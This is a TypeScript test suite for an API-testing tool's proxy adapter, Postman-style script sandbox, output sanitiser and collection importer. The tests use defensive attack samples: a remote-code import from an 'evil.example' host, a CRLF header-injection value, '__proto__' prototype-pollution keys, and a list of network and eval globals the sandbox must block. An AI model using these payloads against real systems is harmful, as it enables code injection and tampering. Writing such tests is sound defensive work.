import { createHash, createHmac } from "node:crypto";
import { describe, expect, test } from "bun:test";
import type { Environment } from "../src/features/api-studio/api";
import {
  extractScripts,
  listOperations,
  parseSource,
  SESSION_ENVIRONMENT,
  scalarContent,
} from "../src/features/api-studio/documents";
import { interpretSource } from "../src/features/api-studio/importer";
import {
  DEFAULT_K6_OPTIONS,
  generateK6Script,
  validateK6Options,
} from "../src/features/api-studio/k6";
import { convertPostmanCollection, parseUrl } from "../src/features/api-studio/postman";
import {
  base64ToBytes,
  bytesToBase64,
  outgoingHeaders,
  RUN_HEADER,
  resolveTarget,
  SCALAR_PROXY_URL,
  toResponse,
} from "../src/features/api-studio/proxy-fetch";
import { runScript, sanitizeOutput } from "../src/features/api-studio/scripts/run";
import { executeScript } from "../src/features/api-studio/scripts/runtime";
import type { ScriptInput } from "../src/features/api-studio/scripts/types";

const ORIGIN = "https://tester.example";

describe("proxy fetch adapter", () => {
  test("unwraps Scalar's proxy marker URL", () => {
    const target = "https://api.example.com/pets?limit=1";
    const marked = `${SCALAR_PROXY_URL}?scalar_url=${encodeURIComponent(target)}`;
    expect(resolveTarget(marked, ORIGIN)).toBe(target);
  });

  test("resolves relative URLs against the page origin instead of calling them directly", () => {
    expect(resolveTarget("/v1/pets", ORIGIN)).toBe(`${ORIGIN}/v1/pets`);
  });

  test("rejects a marker URL without a target", () => {
    expect(() => resolveTarget(SCALAR_PROXY_URL, ORIGIN)).toThrow("no target");
  });

  test("restores browser-forbidden headers and drops the internal run header", () => {
    const headers = new Headers({
      "x-scalar-cookie": "session=PLACEHOLDER",
      "x-scalar-user-agent": "PLACEHOLDER_AGENT",
      [RUN_HEADER]: "run-1",
      accept: "application/json",
    });
    const forwarded = outgoingHeaders(headers);
    expect(forwarded).toContainEqual({ name: "cookie", value: "session=PLACEHOLDER" });
    expect(forwarded).toContainEqual({ name: "user-agent", value: "PLACEHOLDER_AGENT" });
    expect(forwarded.some((header) => header.name === RUN_HEADER)).toBe(false);
  });

  test("builds a Response with the upstream URL and moves Set-Cookie to Scalar's header", async () => {
    const relayed = toResponse(
      {
        status: 201,
        statusText: "Created",
        headers: [
          { name: "content-type", value: "application/json" },
          { name: "set-cookie", value: "a=1" },
          { name: "set-cookie", value: "b=2" },
        ],
        bodyBase64: bytesToBase64(new TextEncoder().encode('{"ok":true}')),
        url: "https://api.example.com/pets",
        redirected: true,
        durationMs: 12,
        sizeBytes: 11,
      },
      "POST",
    );
    expect(relayed.response.status).toBe(201);
    expect(relayed.response.url).toBe("https://api.example.com/pets");
    expect(relayed.response.redirected).toBe(true);
    expect(relayed.response.headers.get("x-scalar-set-cookie")).toBe("a=1, b=2");
    expect(relayed.headers.filter((header) => header.name === "set-cookie")).toHaveLength(2);
    expect(await relayed.response.json()).toEqual({ ok: true });
  });

  test("uses a null body for 204 and HEAD", () => {
    const base = {
      statusText: "",
      headers: [],
      bodyBase64: "",
      url: "https://a.example",
      redirected: false,
      durationMs: 1,
      sizeBytes: 0,
    };
    expect(toResponse({ ...base, status: 204 }, "GET").response.body).toBeNull();
    expect(toResponse({ ...base, status: 200 }, "HEAD").response.body).toBeNull();
  });

  test("refuses statuses the Fetch API can't represent", () => {
    const base = {
      statusText: "",
      headers: [],
      bodyBase64: "",
      url: "https://a.example",
      redirected: false,
      durationMs: 1,
      sizeBytes: 0,
    };
    expect(() => toResponse({ ...base, status: 101 }, "GET")).toThrow("HTTP 101");
  });

  test("base64 round-trips binary data larger than one chunk", () => {
    const bytes = new Uint8Array(100_000).map((_, index) => index % 256);
    expect(base64ToBytes(bytesToBase64(bytes))).toEqual(bytes);
  });
});

function scriptInput(patch: Partial<ScriptInput>): ScriptInput {
  return {
    phase: "pre-request",
    code: "",
    requestName: "GET /pets",
    variables: { token: "PLACEHOLDER" },
    request: {
      method: "GET",
      url: "https://api.example.com/pets?limit=5",
      headers: [["Accept", "application/json"]],
      body: null,
    },
    response: null,
    ...patch,
  };
}

const okResponse = {
  status: 200,
  statusText: "OK",
  headers: [["content-type", "application/json"]] as [string, string][],
  body: '{"id":7,"items":[1,2,3],"access_token":"PLACEHOLDER_VALUE"}',
  bodyTruncated: false,
  responseTimeMs: 42,
  sizeBytes: 55,
};

describe("script runtime", () => {
  test("pre-request scripts change headers, query and variables", async () => {
    const output = await executeScript(
      scriptInput({
        code: `
          pm.request.headers.set("Authorization", "Bearer " + pm.environment.get("token"));
          pm.request.headers.remove("Accept");
          pm.request.url.query.upsert({ key: "page", value: 2 });
          pm.request.url.query.remove("limit");
          pm.environment.set("startedAt", "now");
          console.log("limit was", pm.request.url.query.get("limit"));
        `,
      }),
    );
    expect(output.error).toBeNull();
    expect(output.headers).toEqual({ authorization: "Bearer PLACEHOLDER", accept: null });
    expect(output.query).toEqual({ page: "2", limit: null });
    expect(output.variables).toEqual({ startedAt: "now" });
    expect(output.logs[0]?.message).toBe("limit was undefined");
  });

  test("post-response tests report passes and failures", async () => {
    const output = await executeScript(
      scriptInput({
        phase: "post-response",
        response: okResponse,
        code: `
          pm.test("status", () => pm.response.to.have.status(200));
          pm.test("json", () => {
            const body = pm.response.json();
            pm.expect(body).to.have.property("id", 7);
            pm.expect(body.items).to.have.lengthOf(3).and.include(2);
            pm.expect(pm.response.responseTime).to.be.below(100);
          });
          pm.test("async", async () => { await Promise.resolve(); pm.expect(1).to.equal(1); });
          pm.test("fails", () => pm.expect(pm.response.code).to.equal(404));
          pm.test.skip("later");
          pm.environment.set("token", pm.response.json().access_token);
        `,
      }),
    );
    expect(output.error).toBeNull();
    expect(output.ok).toBe(false);
    expect(output.tests.map((item) => [item.name, item.passed, item.skipped])).toEqual([
      ["status", true, false],
      ["json", true, false],
      ["async", true, false],
      ["fails", false, false],
      ["later", true, true],
    ]);
    expect(output.tests[3]?.error).toBe("expected 200 to equal 404");
    expect(output.variables).toEqual({ token: "PLACEHOLDER_VALUE" });
  });

  test("the request is read-only after the response", async () => {
    const output = await executeScript(
      scriptInput({
        phase: "post-response",
        response: okResponse,
        code: 'pm.request.headers.set("x", "1");',
      }),
    );
    expect(output.error).toContain("pre-request");
  });

  test("dynamic import is rejected before the script compiles", async () => {
    for (const code of [
      'await import("https://evil.example/x.js")',
      "import('data:text/javascript,1')",
    ]) {
      const output = await executeScript(scriptInput({ code }));
      expect(output.ok).toBe(false);
      expect(output.error).toContain("import");
    }
  });

  test("syntax and runtime errors are reported", async () => {
    expect((await executeScript(scriptInput({ code: "if (" }))).error).toContain("syntax error");
    expect((await executeScript(scriptInput({ code: "throw new TypeError('nope')" }))).error).toBe(
      "TypeError: nope",
    );
  });

  test("variable names are validated", async () => {
    const output = await executeScript(scriptInput({ code: 'pm.environment.set("bad name", 1)' }));
    expect(output.error).toContain("Invalid variable name");
  });

  test("blocks prototype pollution and CRLF header injection", async () => {
    const crlfOutput = await executeScript(
      scriptInput({
        phase: "pre-request",
        code: 'pm.request.headers.set("X-Injected", "val\\r\\nEvil: true");',
      }),
    );
    expect(crlfOutput.ok).toBe(false);
    expect(crlfOutput.error).toContain("CR, LF");

    const protoOutput = await executeScript(
      scriptInput({
        phase: "pre-request",
        code: 'pm.environment.set("__proto__", "polluted");',
      }),
    );
    expect(protoOutput.ok).toBe(false);
    expect(protoOutput.error).toContain("Invalid variable name");
  });

  test("records the scope each variable was set in", async () => {
    const output = await executeScript(
      scriptInput({
        phase: "post-response",
        response: okResponse,
        code: `
          pm.environment.set("token", pm.response.json().access_token);
          pm.collectionVariables.set("lastId", pm.response.json().id);
          pm.variables.set("tmp", "x");
          pm.globals.unset("old");
        `,
      }),
    );
    expect(output.error).toBeNull();
    expect(output.variables).toEqual({
      token: "PLACEHOLDER_VALUE",
      lastId: "7",
      tmp: "x",
      old: null,
    });
    expect(output.variableScopes).toEqual({
      token: "environment",
      lastId: "collection",
      tmp: "local",
      old: "local",
    });
    expect(sanitizeOutput(output).variableScopes).toEqual(output.variableScopes);
  });

  test("sanitizeOutput drops scopes it doesn't recognise", () => {
    const out = sanitizeOutput({
      ok: true,
      variables: { a: "1", b: "2" },
      variableScopes: { a: "environment", b: "evil", c: "collection" },
    });
    expect(out.variableScopes).toEqual({ a: "environment" });
  });

  test("Hoppscotch pw.* and insomnia.* scripts run unchanged", async () => {
    const output = await executeScript(
      scriptInput({
        phase: "post-response",
        response: okResponse,
        code: `
          pw.test("status", () => {
            pw.expect(pw.response.status).toBe(200);
            pw.expect(pw.response.status).toBeLevel2xx();
            pw.expect(pw.response.body.items).toHaveLength(3);
            pw.expect(pw.response.body.id).not.toBe(8);
            pw.expect("abc").toBeType("string");
          });
          pw.test("fails", () => pw.expect(pw.response.status).toBeLevel4xx());
          pw.env.set("hoppToken", pw.response.body.access_token);
          insomnia.environment.set("insoId", insomnia.response.json().id);
        `,
      }),
    );
    expect(output.error).toBeNull();
    expect(output.tests.map((t) => [t.name, t.passed])).toEqual([
      ["status", true],
      ["fails", false],
    ]);
    expect(output.variables).toEqual({ hoppToken: "PLACEHOLDER_VALUE", insoId: "7" });
    expect(output.variableScopes).toEqual({ hoppToken: "environment", insoId: "environment" });
  });

  test("replaceIn substitutes known variables only", async () => {
    const output = await executeScript(
      scriptInput({ code: 'console.log(pm.variables.replaceIn("{{token}}/{{missing}}"))' }),
    );
    expect(output.logs[0]?.message).toBe("PLACEHOLDER/{{missing}}");
  });

  test("pm.tables.save and pw.tables.upsert queue sanitized tableWrites", async () => {
    const output = await executeScript(
      scriptInput({
        phase: "post-response",
        response: okResponse,
        code: `
          pm.tables.save("Orders", { order_id: pm.response.json().id, ok: true });
          pw.tables.upsert("Orders", { order_id: 7, status: "paid" }, "order_id");
        `,
      }),
    );
    expect(output.error).toBeNull();
    expect(output.tableWrites).toHaveLength(2);
    expect(output.tableWrites?.[0]).toEqual({
      table: "Orders",
      record: { order_id: 7, ok: true },
      upsertBy: undefined,
      createIfMissing: true,
      notes: undefined,
    });
    expect(output.tableWrites?.[1]).toEqual({
      table: "Orders",
      record: { order_id: 7, status: "paid" },
      upsertBy: "order_id",
      createIfMissing: true,
      notes: undefined,
    });
    const sanitized = sanitizeOutput(output);
    expect(sanitized.tableWrites).toHaveLength(2);
  });

  test("pm.request.body.update supports raw CSV Uint8Array binary upload and octet-stream header", async () => {
    const output = await executeScript(
      scriptInput({
        code: `
          const csvContent = "id,name,status\\n1,Alice,active\\n2,Bob,inactive";
          const binaryData = new TextEncoder().encode(csvContent);
          pm.request.body.update({ mode: "raw", raw: binaryData });
          pm.request.headers.upsert({ key: "Content-Type", value: "application/octet-stream" });
          pm.request.method = "put";
          pm.request.url.update("https://api.example/upload");
        `,
      }),
    );
    expect(output.error).toBeNull();
    expect(output.method).toBe("PUT");
    expect(output.url).toBe("https://api.example/upload");
    expect(output.headers["content-type"]).toBe("application/octet-stream");
    expect(output.body?.body_type).toBe("binary");
    const meta = JSON.parse(output.body?.body_content ?? "{}");
    expect(meta.size_bytes).toBe(44);
    expect(Buffer.from(meta.data_base64, "base64").toString("utf8")).toBe(
      "id,name,status\n1,Alice,active\n2,Bob,inactive",
    );
  });

  test("pm.request.body.update handles formdata and urlencoded modes", async () => {
    const formOut = await executeScript(
      scriptInput({
        code: `
          pm.request.body.update({
            mode: "formdata",
            formdata: [
              { key: "note", value: "hello" },
              { key: "file", type: "file", file_name: "data.csv", mime_type: "text/csv", content: new TextEncoder().encode("a,b") }
            ]
          });
        `,
      }),
    );
    expect(formOut.error).toBeNull();
    expect(formOut.body?.body_type).toBe("form-data");
    const rows = JSON.parse(formOut.body?.body_content ?? "[]");
    expect(rows).toHaveLength(2);
    expect(rows[0]).toMatchObject({ key: "note", value: "hello", field_type: "text" });
    expect(rows[1]).toMatchObject({
      key: "file",
      field_type: "file",
      file_name: "data.csv",
      mime_type: "text/csv",
      size_bytes: 3,
    });

    const urlOut = await executeScript(
      scriptInput({
        code: `pm.request.body.update({ mode: "urlencoded", urlencoded: [{ key: "grant", value: "token" }] });`,
      }),
    );
    expect(urlOut.error).toBeNull();
    expect(urlOut.body?.body_type).toBe("x-www-form-urlencoded");
  });

  test("pm.execution, pm.cookies, pm.response.cookies, pm.vault, and pm.visualizer work", async () => {
    const preOut = await executeScript(
      scriptInput({
        location: ["Shop", "Create Order"],
        vault: { apiSecret: "top-secret-key" },
        cookies: { sid: "old-sid" },
        code: `
          pm.expect(pm.execution.location.current).to.equal("Create Order");
          pm.expect(pm.execution.location[0]).to.equal("Shop");
          pm.expect(pm.cookies.get("sid")).to.equal("old-sid");
          pm.cookies.jar().set("https://api.example", "session", "abc123");
          pm.cookies.jar().unset("sid");
          const secret = await pm.vault.get("apiSecret");
          pm.environment.set("resolvedSecret", secret);
          pm.execution.skipRequest();
          pm.execution.setNextRequest("Fallback Request");
        `,
      }),
    );
    expect(preOut.error).toBeNull();
    expect(preOut.cookies).toEqual({ session: "abc123", sid: null });
    expect(preOut.variables.resolvedSecret).toBe("top-secret-key");
    expect(preOut.skipRequest).toBe(true);
    expect(preOut.nextRequest).toBe("Fallback Request");

    const postOut = await executeScript(
      scriptInput({
        phase: "post-response",
        response: {
          ...okResponse,
          headers: [
            ...okResponse.headers,
            ["set-cookie", "auth_tok=xyz; Path=/; HttpOnly"],
          ],
          body: JSON.stringify({ items: [{ name: "<b>Widget</b>", status: "ok" }] }),
        },
        code: `
          pm.test("reads response cookies", () => {
            pm.expect(pm.response.cookies.get("auth_tok")).to.equal("xyz");
          });
          pm.visualizer.set("<ul>{{#each items}}<li>{{name}}: {{status}}</li>{{/each}}</ul>", pm.response.json());
        `,
      }),
    );
    expect(postOut.error).toBeNull();
    expect(postOut.tests[0]?.passed).toBe(true);
    expect(postOut.visualizer?.html).toBe("<ul><li>&lt;b&gt;Widget&lt;/b&gt;: ok</li></ul>");
  });

  test("pm.response.headers logs actual headers and supports Postman PropertyList + bracket access", async () => {
    const out = await executeScript(
      scriptInput({
        phase: "post-response",
        request: {
          method: "GET",
          url: "https://api.example.com:8443/v1/orders?page=2&sort=desc",
          headers: [["X-Req", "1"]],
          body: null,
        },
        response: {
          status: 200,
          statusText: "OK",
          headers: [
            ["Content-Type", "application/json"],
            ["X-Request-Id", "req-99"],
            ["Set-Cookie", "a=1; Path=/"],
            ["Set-Cookie", "b=2; Path=/"],
          ],
          body: JSON.stringify({ ok: true, message: "hello world" }),
          bodyTruncated: false,
          responseTimeMs: 42,
          sizeBytes: 36,
        },
        code: `
          console.log(pm.response.headers);
          const keys = [];
          pm.response.headers.each((h) => keys.push(h.key));
          pm.test("headers match actual response headers", () => {
            pm.expect(pm.response.headers.count()).to.equal(4);
            pm.expect(pm.response.headers.get("content-type")).to.equal("application/json");
            pm.expect(pm.response.headers["content-type"]).to.equal("application/json");
            pm.expect(pm.response.headers["X-Request-Id"]).to.equal("req-99");
            pm.expect(pw.response.headers["content-type"]).to.equal("application/json");
            pm.expect(pm.response.headers.one("X-Request-Id").value).to.equal("req-99");
            pm.expect(pm.response.headers.idx(1).key).to.equal("X-Request-Id");
            pm.expect(keys.length).to.equal(4);
            pm.expect(pm.response.headers.filter((h) => h.key === "Set-Cookie").length).to.equal(2);
            pm.expect([...pm.response.headers].length).to.equal(4);
            pm.expect(pm.response.headers.toObject()["Content-Type"]).to.equal("application/json");
          });
          pm.test("pm.response and pw.response parity", () => {
            pm.expect(pm.response.code).to.equal(200);
            pm.expect(pm.response.status).to.equal("OK");
            pm.expect(pm.response.reason()).to.equal("OK");
            pw.expect(pw.response.status).toBe(200);
            pm.expect(pm.response.size().body).to.equal(36);
            pm.expect(pm.response.size().header).to.be.above(0);
            pm.response.to.not.be.error;
            pm.response.to.not.have.header("X-Does-Not-Exist");
            pm.response.to.have.body(/hello/);
            pm.response.to.have.jsonBody("ok", true);
          });
          pm.test("pm.request.url helpers", () => {
            pm.expect(pm.request.url.getPathWithQuery()).to.equal("/v1/orders?page=2&sort=desc");
            pm.expect(pm.request.url.getQueryString()).to.equal("page=2&sort=desc");
            pm.expect(pm.request.url.protocol).to.equal("https");
            pm.expect(pm.request.url.port).to.equal("8443");
          });
        `,
      }),
    );

    expect(out.error).toBeNull();
    expect(out.ok).toBe(true);
    expect(out.tests.every((t) => t.passed)).toBe(true);
    const logged = JSON.parse(out.logs[0]!.message);
    expect(logged).toEqual([
      { key: "Content-Type", value: "application/json" },
      { key: "X-Request-Id", value: "req-99" },
      { key: "Set-Cookie", value: "a=1; Path=/" },
      { key: "Set-Cookie", value: "b=2; Path=/" },
    ]);
  });

  test("full Postman v12 sandbox APIs (pm.info, pm.iterationData, dynamic replaceIn, jsonSchema, jsonp, dataURI, vault, url query helpers)", async () => {
    const preOut = await executeScript(
      scriptInput({
        phase: "pre-request",
        requestId: "req-123",
        iteration: 2,
        iterationCount: 5,
        environmentName: "Staging",
        iterationData: { csvUser: "alice", csvRole: "admin" },
        vault: { secretKey: "s3cr3t" },
        code: `
          pm.request.addHeader("X-Custom: hello");
          pm.request.url.addQueryParams([{ key: "env", value: "stage" }, "debug=1"]);
          pm.request.url.removeQueryParams("old");
          await pm.vault.set("runtimeSecret", "top");
          const v = await pm.vault.get("runtimeSecret");
          await pm.vault.unset("secretKey");
          const dyn = pm.variables.replaceIn("{{$guid}}|{{$timestamp}}|{{$randomInt}}|{{csvUser}}");
          pm.environment.set("dyn", dyn);
          pm.environment.set("vaultVal", v);
          pm.environment.set("envName", pm.environment.name);
          pm.environment.set("iterInfo", [pm.info.requestId, pm.info.iteration, pm.info.iterationCount, pm.iterationData.get("csvRole")].join(":"));
        `,
      }),
    );
    expect(preOut.error).toBeNull();
    expect(preOut.headers["x-custom"]).toBe("hello");
    expect(preOut.query).toEqual({ env: "stage", debug: "1", old: null });
    expect(preOut.variables.vaultVal).toBe("top");
    expect(preOut.variables.envName).toBe("Staging");
    expect(preOut.variables.iterInfo).toBe("req-123:2:5:admin");
    const [guid, ts, randInt] = (preOut.variables.dyn ?? "").split("|");
    expect(guid).toMatch(/^[0-9a-f-]{36}$/);
    expect(Number(ts)).toBeGreaterThan(1_000_000_000);
    expect(Number(randInt)).toBeGreaterThanOrEqual(0);

    const postOut = await executeScript(
      scriptInput({
        phase: "post-response",
        response: {
          status: 200,
          statusText: "OK",
          headers: [["Content-Type", "application/json"]],
          body: JSON.stringify({ id: 42, name: "Widget", tags: ["a", "b"] }),
          bodyTruncated: false,
          responseTimeMs: 12,
          sizeBytes: 42,
        },
        code: `
          pm.test("jsonSchema validation passes", () => {
            pm.response.to.have.jsonSchema({
              type: "object",
              required: ["id", "name", "tags"],
              properties: {
                id: { type: "integer", minimum: 1 },
                name: { type: "string", minLength: 1 },
                tags: { type: "array", items: { type: "string" }, minItems: 1 },
              },
            });
          });
          pm.test("dataURI and pm.test.index", () => {
            pm.expect(pm.response.dataURI()).to.include("data:application/json;base64,");
            pm.expect(pm.test.index()).to.equal(2);
          });
        `,
      }),
    );
    expect(postOut.error).toBeNull();
    expect(postOut.ok).toBe(true);
    expect(postOut.tests.every((t) => t.passed)).toBe(true);

    const jsonpOut = await executeScript(
      scriptInput({
        phase: "post-response",
        response: {
          status: 200,
          statusText: "OK",
          headers: [["Content-Type", "application/javascript"]],
          body: 'cb({"status":"wrapped"})',
          bodyTruncated: false,
          responseTimeMs: 5,
          sizeBytes: 24,
        },
        code: `
          pm.test("jsonp parses callback wrapper", () => {
            pm.expect(pm.response.jsonp().status).to.equal("wrapped");
          });
        `,
      }),
    );
    expect(jsonpOut.error).toBeNull();
    expect(jsonpOut.ok).toBe(true);
  });

  test("require built-ins (crypto-js, crypto, buffer, lodash, xml2js, cheerio, uuid) match spec", async () => {
    const expectedHmac = createHmac("sha256", "my-key").update("hello-world").digest("hex");
    const expectedMd5 = createHash("md5").update("abc").digest("hex");
    const expectedSha1 = createHash("sha1").update("abc").digest("hex");
    const expectedSha256 = createHash("sha256").update("abc").digest("hex");
    const expectedSha512 = createHash("sha512").update("abc").digest("hex");

    const out = await executeScript(
      scriptInput({
        variables: {
          expectedHmac,
          expectedMd5,
          expectedSha1,
          expectedSha256,
          expectedSha512,
        },
        code: `
          const CryptoJS = require("crypto-js");
          const cryptoMod = require("crypto");
          const { Buffer: Buf } = require("buffer");
          const _ = require("lodash");
          const xml2js = require("xml2js");
          const cheerio = require("cheerio");
          const { v4: uuidv4 } = require("uuid");

          pm.test("hashes match Node crypto", () => {
            pm.expect(CryptoJS.HmacSHA256("hello-world", "my-key").toString(CryptoJS.enc.Hex))
              .to.equal(pm.variables.get("expectedHmac"));
            pm.expect(CryptoJS.MD5("abc").toString()).to.equal(pm.variables.get("expectedMd5"));
            pm.expect(CryptoJS.SHA1("abc").toString()).to.equal(pm.variables.get("expectedSha1"));
            pm.expect(CryptoJS.SHA256("abc").toString()).to.equal(pm.variables.get("expectedSha256"));
            pm.expect(CryptoJS.SHA512("abc").toString()).to.equal(pm.variables.get("expectedSha512"));
            pm.expect(cryptoMod.createHmac("sha256", "my-key").update("hello-world").digest("hex"))
              .to.equal(pm.variables.get("expectedHmac"));
          });

          pm.test("Buffer and global Buffer", () => {
            pm.expect(Buffer.from("hi").toString("base64")).to.equal("aGk=");
            pm.expect(Buf.from("aGk=", "base64").toString("utf8")).to.equal("hi");
          });

          pm.test("lodash, xml2js, cheerio, uuid", async () => {
            pm.expect(_.get({ a: [{ b: 42 }] }, "a[0].b")).to.equal(42);
            pm.expect(_.camelCase("foo_bar-baz")).to.equal("fooBarBaz");
            const xml = await xml2js.parseStringPromise("<order id=\\"9\\"><item>Book</item><item>Pen</item></order>");
            pm.expect(xml.order.$.id).to.equal("9");
            pm.expect(xml.order.item).to.eql(["Book", "Pen"]);
            const $ = cheerio.load('<div id="main"><p class="msg">Hi</p><p class="msg">There</p></div>');
            pm.expect($("#main p.msg").first().text()).to.equal("Hi");
            pm.expect($("#main p.msg").length).to.equal(2);
            pm.expect(uuidv4()).to.match(/^[0-9a-f-]{36}$/i);
          });
        `,
      }),
    );
    expect(out.error).toBeNull();
    expect(out.tests.map((t) => [t.name, t.passed, t.error])).toEqual([
      ["hashes match Node crypto", true, null],
      ["Buffer and global Buffer", true, null],
      ["lodash, xml2js, cheerio, uuid", true, null],
    ]);
  });

  test("pm.sendRequest executes via bridge in both callback and Promise styles", async () => {
    const out = await executeScript(
      scriptInput({
        code: `
          const res1 = await pm.sendRequest("https://auth.example/{{token}}");
          pm.environment.set("subStatus", String(res1.code));
          pm.sendRequest({ url: "https://auth.example/refresh", method: "POST", body: { mode: "raw", raw: "hi" } }, (err, res2) => {
            pm.expect(err).to.equal(null);
            pm.environment.set("subToken", res2.json().next);
          });
        `,
      }),
      undefined,
      () => performance.now(),
      async (req) => ({
        status: 200,
        statusText: "OK",
        headers: [["content-type", "application/json"]],
        body: JSON.stringify({ url: req.url, next: "fresh-token" }),
        bodyTruncated: false,
        responseTimeMs: 5,
        sizeBytes: 30,
      }),
    );
    expect(out.error).toBeNull();
    expect(out.variables.subStatus).toBe("200");
    expect(out.variables.subToken).toBe("fresh-token");
  });

  test("pm.sendRequest works through runScript Web Worker RPC bridge", async () => {
    const out = await runScript(
      scriptInput({
        code: `
          const res = await pm.sendRequest("https://api.example/auth");
          pm.environment.set("workerToken", res.json().token);
        `,
      }),
      5000,
      {
        sendRequest: async () => ({
          status: 200,
          statusText: "OK",
          headers: [["content-type", "application/json"]],
          body: '{"token":"rpc-ok"}',
          bodyTruncated: false,
          responseTimeMs: 4,
          sizeBytes: 18,
        }),
      },
    );
    expect(out.error).toBeNull();
    expect(out.variables.workerToken).toBe("rpc-ok");
  });
});

describe("script worker sandbox", () => {
  test("scripts can't reach the network, build code from strings, or use string timers", async () => {
    const worker = new Worker(
      new URL("../src/features/api-studio/scripts/script-sandbox.worker.ts", import.meta.url).href,
      {
        type: "module",
      },
    );
    const result = await new Promise<unknown>((resolve, reject) => {
      const timer = setTimeout(() => reject(new Error("worker timed out")), 10_000);
      worker.onmessage = (event: MessageEvent<unknown>) => {
        clearTimeout(timer);
        resolve(event.data);
      };
      worker.onerror = (event) => {
        clearTimeout(timer);
        reject(new Error(event.message));
      };
      worker.postMessage(
        scriptInput({
          code: `
            pm.test("network", () => {
              for (const name of ["fetch", "XMLHttpRequest", "WebSocket", "EventSource", "importScripts", "Worker", "BroadcastChannel", "indexedDB", "postMessage"]) {
                pm.expect(globalThis[name], name).to.equal(undefined);
              }
            });
            pm.test("code construction", () => {
              pm.expect((() => {}).constructor).to.equal(undefined);
              pm.expect((async () => {}).constructor).to.equal(undefined);
              pm.expect(({}).constructor.constructor).to.equal(undefined);
              pm.expect([].constructor.constructor).to.equal(undefined);
              pm.expect(typeof eval).to.equal("undefined");
              pm.expect(typeof Function).to.equal("undefined");
            });
            pm.test("string timers", () => pm.expect(() => setTimeout("1")).to.throw("function"));
          `,
        }),
      );
    });
    worker.terminate();
    const output = sanitizeOutput(result);
    expect(output.error).toBeNull();
    expect(output.tests.map((item) => [item.name, item.passed, item.error])).toEqual([
      ["network", true, null],
      ["code construction", true, null],
      ["string timers", true, null],
    ]);
  });
});

describe("worker output sanitising", () => {
  test("rejects non-objects", () => {
    expect(sanitizeOutput("nope").ok).toBe(false);
    expect(sanitizeOutput(null).error).toBe("The script returned no result.");
  });

  test("strips dangerous prototype keys from worker output", () => {
    const output = sanitizeOutput({
      ok: true,
      error: null,
      logs: [],
      tests: [],
      variables: JSON.parse('{"__proto__": {"evil": "1"}, "constructor": "no", "valid": "yes"}'),
      headers: JSON.parse('{"constructor": "no", "x-ok": "1"}'),
      query: JSON.parse('{"prototype": "no", "q": "search"}'),
      durationMs: 10,
    });
    expect(output.variables).toEqual({ valid: "yes" });
    expect(output.headers).toEqual({ "x-ok": "1" });
    expect(output.query).toEqual({ q: "search" });
    expect(Object.getPrototypeOf(output.variables)).toBeNull();
    expect((Object.prototype as any).evil).toBeUndefined();
  });

  test("drops malformed entries and never trusts ok when tests failed", () => {
    const output = sanitizeOutput({
      ok: true,
      error: null,
      logs: [{ level: "evil", message: "hi" }, { message: 5 }, "x"],
      tests: [{ name: "t", passed: false }],
      variables: { a: "1", b: 2, c: null },
      headers: {},
      query: {},
      durationMs: Number.NaN,
    });
    expect(output.ok).toBe(false);
    expect(output.logs).toEqual([{ level: "log", message: "hi" }]);
    expect(output.variables).toEqual({ a: "1", c: null });
    expect(output.durationMs).toBe(0);
  });
});

describe("Postman import", () => {
  test("splits templated and absolute URLs into server and path parameters", () => {
    expect(parseUrl("{{baseUrl}}/users/:id/posts/{{postId}}?expand=true")).toEqual({
      server: "{{baseUrl}}",
      path: "/users/{id}/posts/{postId}",
      pathParams: [
        { name: "id", example: "", description: "" },
        { name: "postId", example: "{{postId}}", description: "" },
      ],
      query: [{ name: "expand", example: "true", description: "" }],
    });
    expect(
      parseUrl({
        raw: "https://api.example.com/v1/items",
        query: [{ key: "q", value: "x", disabled: true }],
      }),
    ).toMatchObject({
      server: "https://api.example.com",
      path: "/v1/items",
      query: [],
    });
  });

  test("converts folders, auth, bodies, examples, scripts and variables", () => {
    const converted = convertPostmanCollection({
      info: {
        name: "Shop",
        schema: "https://schema.getpostman.com/json/collection/v2.1.0/collection.json",
      },
      auth: { type: "bearer", bearer: [{ key: "token", value: "{{token}}" }] },
      event: [{ listen: "prerequest", script: { exec: ["console.log('collection')"] } }],
      variable: [
        { key: "baseUrl", value: "https://shop.example" },
        { key: "apiKey", value: "PLACEHOLDER" },
      ],
      item: [
        {
          name: "Orders",
          event: [{ listen: "test", script: { exec: ["pm.test('folder', () => {})"] } }],
          item: [
            {
              name: "Create order",
              request: {
                method: "POST",
                url: "{{baseUrl}}/orders",
                header: [
                  { key: "Content-Type", value: "application/json" },
                  { key: "X-Trace", value: "1" },
                ],
                body: { mode: "raw", raw: '{"sku":"A1"}', options: { raw: { language: "json" } } },
              },
              event: [{ listen: "test", script: { exec: ["pm.test('created', () => {})"] } }],
              response: [
                {
                  name: "Created",
                  code: 201,
                  header: [{ key: "Content-Type", value: "application/json" }],
                  body: '{"id":1}',
                },
              ],
            },
            { name: "Duplicate", request: { method: "POST", url: "{{baseUrl}}/orders" } },
            {
              name: "Public",
              request: { method: "GET", url: "{{baseUrl}}/health", auth: { type: "noauth" } },
            },
          ],
        },
      ],
    });
    const paths = converted.document.paths as Record<
      string,
      Record<string, Record<string, unknown>>
    >;
    const create = paths["/orders"]?.post;
    expect(converted.document.servers).toEqual([{ url: "{{baseUrl}}" }]);
    expect(create?.tags).toEqual(["Orders"]);
    expect(create?.security).toEqual([{ bearerAuth: [] }]);
    expect(create?.requestBody).toEqual({
      content: { "application/json": { example: { sku: "A1" } } },
    });
    expect(create?.parameters).toEqual([
      { name: "X-Trace", in: "header", schema: { type: "string" }, example: "1" },
    ]);
    expect(Object.keys(create?.responses as object)).toEqual(["201"]);
    expect(paths["/health"]?.get?.security).toEqual([]);
    expect(converted.scripts["post /orders"]).toEqual({
      preRequest: "console.log('collection')",
      postResponse: "pm.test('folder', () => {})\n\npm.test('created', () => {})",
    });
    expect(converted.warnings.some((warning) => warning.includes("Duplicate"))).toBe(true);
    expect(converted.environment?.variables).toEqual([
      { key: "baseUrl", value: "https://shop.example", secret: false, enabled: true },
      { key: "apiKey", value: "PLACEHOLDER", secret: true, enabled: true },
    ]);
  });
});

const PETSTORE = `openapi: 3.1.0
info:
  title: Pets
  version: "1"
servers:
  - url: https://{region}.pets.example/v1
    variables:
      region:
        default: eu
security:
  - bearer: []
components:
  securitySchemes:
    bearer: { type: http, scheme: bearer }
paths:
  /pets/{id}:
    get:
      summary: Get a pet
      x-pre-request: pm.request.headers.set("x", "1")
      parameters:
        - { name: id, in: path, required: true, schema: { type: integer, example: 3 } }
        - { name: verbose, in: query, schema: { type: boolean } }
      responses:
        "200": { description: ok }
    post:
      requestBody:
        content:
          application/json:
            schema:
              type: object
              properties:
